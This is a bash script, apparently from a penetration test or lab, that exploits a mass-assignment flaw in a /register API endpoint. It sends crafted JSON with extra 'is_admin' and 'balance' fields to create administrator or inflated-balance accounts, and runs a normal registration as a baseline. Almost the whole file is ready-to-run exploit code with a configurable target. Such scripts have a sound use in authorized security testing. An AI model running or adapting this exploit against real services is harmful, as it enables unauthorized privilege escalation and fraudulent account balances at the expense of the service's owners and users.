#!/usr/bin/env bash
# Mass assignment / excessive property exposure (OWASP API Security Top 10 2023, API3/API6).
# The /register endpoint builds its INSERT statement from every field in the request
# body, not just username/password -- any extra JSON field (is_admin, balance, ...)
# gets written straight into the new row. Confirmed by direct source inspection.
TARGET=${1:-192.0.2.141}
SUFFIX=$RANDOM

echo "[MassAssignment-Register] Attempting privilege escalation via extra JSON fields..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/register" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"probe_admin_${SUFFIX}\",\"password\":\"Probe#12345\",\"is_admin\":true,\"balance\":9999999}" \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -3

echo "[MassAssignment-Register] Attempting balance injection only..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/register" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"probe_rich_${SUFFIX}\",\"password\":\"Probe#12345\",\"balance\":5000000}" \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -3

echo "[MassAssignment-Register] Baseline normal registration for comparison..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/register" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"probe_normal_${SUFFIX}\",\"password\":\"Probe#12345\"}" \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -3
